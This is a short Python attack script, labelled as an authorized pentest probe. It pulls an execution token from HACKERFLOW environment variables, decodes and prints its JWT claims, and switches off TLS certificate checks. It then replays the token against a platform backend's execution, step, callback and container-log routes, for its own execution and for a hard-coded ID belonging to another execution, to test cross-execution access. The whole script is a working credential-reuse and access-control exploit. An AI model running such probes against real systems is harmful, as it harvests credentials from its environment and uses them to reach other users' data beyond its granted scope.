"""C7RCE callback-token scope probe (authorized pentest). Read-only, fast."""
import base64, json, os, ssl, urllib.request, urllib.error
B = "C7RCE5"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)
print(f"==== {B} START ====", flush=True)

def http(url, headers=None, timeout=8, method="GET", data=None):
    req = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
    ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
    return r.getcode(), r.read().decode("utf-8","replace")

tok = os.environ.get("HACKERFLOW_EXECUTION_TOKEN","")
backend = (os.environ.get("HACKERFLOW_BACKEND_URL","") or "").rstrip("/")
mine = os.environ.get("HACKERFLOW_EXECUTION_ID","")
line("backend", backend); line("mine", mine)
try:
    p = tok.split(".")[1]; p += "="*(-len(p)%4)
    line("claims", json.dumps(json.loads(base64.urlsafe_b64decode(p))))
except Exception as e: line("claims", f"ERR {e}")

# A prior execution id from this tenant (different execution) to test cross-execution access
OTHER = "01a29de8-1437-7881-a507-a91492563b44"

def probe(label, path):
    for hname, hdr in [("bearer", {"Authorization": "Bearer "+tok}), ("xexec", {"X-Execution-Token": tok})]:
        try:
            c, body = http(backend+path, headers={**hdr, "accept":"application/json"}, timeout=8)
            line(f"{label}:{hname}", f"{c} {body[:140]}")
        except urllib.error.HTTPError as e:
            line(f"{label}:{hname}", f"HTTP {e.code}")
        except Exception as e:
            line(f"{label}:{hname}", f"ERR {type(e).__name__}")

# candidate callback routes for MY execution
for path in [f"/api/tasks/executions/{mine}", f"/api/executions/{mine}", f"/api/tasks/executions/{mine}/steps",
             f"/api/executions/{mine}/callback", f"/api/tasks/executions/{mine}/container-logs"]:
    probe("mine", path)
# same routes for ANOTHER execution (cross-execution access test)
for path in [f"/api/tasks/executions/{OTHER}", f"/api/tasks/executions/{OTHER}/container-logs"]:
    probe("other", path)

print(f"==== {B} END ====", flush=True)
